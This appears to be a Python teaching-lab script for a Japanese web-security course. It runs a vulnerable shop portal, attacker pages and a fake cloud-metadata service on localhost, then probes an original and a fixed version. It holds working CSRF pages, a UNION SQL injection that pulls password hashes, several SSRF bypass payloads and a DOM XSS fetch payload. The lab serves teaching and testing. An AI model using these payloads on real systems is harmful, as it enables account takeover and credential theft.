"""11-02 の実験：店舗ポータル・攻撃者のページ・社内だけのサービスを、自分のパソコンの中で動かす。

    python 11-sec/02-web/tools/web_lab.py serve original   # ブラウザで試すとき（Ctrl-C で止める）
    python 11-sec/02-web/tools/web_lab.py serve fixed
    python 11-sec/02-web/tools/web_lab.py probe            # サーバー側の攻撃（SQL インジェクション・SSRF）を両方の版で試す

全部 127.0.0.1 だけで待ち受ける。外には何も送らない。
    8601  店舗ポータル（ブラウザでは http://localhost:8601 で開く）
    8602  攻撃者のページ（http://localhost:8602。ポータルと「同じサイト」で、ポートだけ違う）
    8603  攻撃者のページ（http://127.0.0.1:8603。ポータルとは「別のサイト」）
    8604  社内だけのサービスのつもり（クラウドの「メタデータ」をまねた、練習用の偽の鍵を返す）
"""

import json
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, quote, urlparse

L = Path(__file__).resolve().parent.parent
APPS = {"original": L / "app" / "portal.py", "fixed": L / "app" / "portal_fixed.py"}
TARGET = "http://localhost:8601"
OUT = L / "fixtures" / "server_probes.json"
META = "http://127.0.0.1:8604/latest/meta-data/iam/credentials"

ATTACK = {
    "/csrf-get.html": f"""<!doctype html><meta charset="utf-8"><p>当選しました！
<script>location = "{TARGET}/settings/email?to=evil-get@example.net";</script>""",
    "/csrf-post.html": f"""<!doctype html><meta charset="utf-8"><p>当選しました！
<form id="f" method="post" action="{TARGET}/settings/email"><input type="hidden" name="to" value="evil-post@example.net"></form>
<script>document.getElementById("f").submit();</script>""",
    "/csrf-img.html": f"""<!doctype html><meta charset="utf-8"><p>当選しました！
<img src="{TARGET}/settings/email?to=evil-img@example.net" width="1" height="1">""",
}


class Meta(BaseHTTPRequestHandler):
    def do_GET(self):
        body = json.dumps({"AccessKeyId": "LAB-FAKE-KEY-0001", "SecretAccessKey": "lab-fake-secret-not-real",
                           "Note": "練習用の偽の鍵。社内からしか届かないはずのサービス"}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class Evil(BaseHTTPRequestHandler):
    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", parse_qs(u.query).get("to", ["/"])[0])
            self.end_headers()
            return
        page = ATTACK.get(u.path)
        self.send_response(200 if page else 404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write((page or "").encode())

    def log_message(self, *a):
        pass


def start_helpers():
    servers = [ThreadingHTTPServer(("127.0.0.1", 8604), Meta), ThreadingHTTPServer(("127.0.0.1", 8602), Evil),
               ThreadingHTTPServer(("127.0.0.1", 8603), Evil)]
    for s in servers:
        threading.Thread(target=s.serve_forever, daemon=True).start()
    return servers


def start_app(version):
    p = subprocess.Popen([sys.executable, str(APPS[version]), "8601"], stdout=subprocess.PIPE, text=True)
    p.stdout.readline()
    return p


def get(url):
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"{}")


def probe(version):
    res = []
    p = start_app(version)
    try:
        def add(name, kind, worked, evidence):
            res.append({"probe": name, "kind": kind, "attack_worked": worked, "evidence": evidence})
        code, b = get(f"{TARGET}/search?q=" + quote("x' UNION SELECT email, password_hash FROM users--"))
        leaked = [r for r in b.get("rows", []) if "@" in str(r[0])]
        add("sqli_union", "SQL インジェクション", bool(leaked), f"{code}：利用者のメールとパスワードのハッシュ {len(leaked)} 件")
        code, b = get(f"{TARGET}/search?q=" + quote("'"))
        add("sqli_error", "SQL インジェクション", "sql" in b or "error" in b and "syntax" in str(b.get("error")),
            f"{code}：" + ("SQL の文と失敗の中身が返った" if "sql" in b else "中身のない結果"))
        tricks = [("ssrf_direct", META), ("ssrf_localhost", META.replace("127.0.0.1", "localhost")),
                  ("ssrf_decimal", META.replace("127.0.0.1", "2130706433")), ("ssrf_short", META.replace("127.0.0.1", "127.1")),
                  ("ssrf_redirect", "http://localhost:8602/redirect?to=" + quote(META, safe="")),
                  ("ssrf_file", "file:///etc/services")]
        # 「@」を使う URL などの、名前の問い合わせ（DNS）が外へ出る試しは、ここではしない（H1 の判定で扱う）
        for name, url in tricks:
            code, b = get(f"{TARGET}/preview?url=" + quote(url, safe=""))
            body = str(b.get("body", ""))
            worked = "LAB-FAKE-KEY" in body or (name == "ssrf_file" and code == 200)
            ev = ("偽の鍵が返った" if "LAB-FAKE-KEY" in body else
                  f"ローカルのファイルが読めた（{len(body)} 文字）" if worked else str(b.get("error", ""))[:60])
            add(name, "SSRF", worked, f"{code}：{ev}")
    finally:
        p.terminate()
        p.wait()
    return res


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "probe"
    helpers = start_helpers()
    if cmd == "serve":
        version = sys.argv[2] if len(sys.argv) > 2 else "original"
        p = start_app(version)
        print(f"ポータル（{version}）：{TARGET}/login?user=alice → {TARGET}/api/me")
        for path in ATTACK:
            print(f"攻撃のページ：同じサイト http://localhost:8602{path}　別のサイト http://127.0.0.1:8603{path}")
        print(f"DOM の XSS：{TARGET}/note#<img src=x onerror=\"fetch('/__report',{{method:'POST',body:document.domain}})\">")
        print("記録：11-sec/02-web/out/events.jsonl（Ctrl-C で止める）")
        try:
            p.wait()
        except KeyboardInterrupt:
            p.terminate()
    else:
        out = {v: probe(v) for v in (sys.argv[2:] or list(APPS))}
        for v, rows in out.items():
            for r in rows:
                print(f"{v:8} {r['probe']:27} {'通った' if r['attack_worked'] else '防げた'}  {r['evidence']}")
        OUT.write_text(json.dumps(out, ensure_ascii=False, indent=1) + "\n", encoding="utf-8")
    for s in helpers:
        s.shutdown()
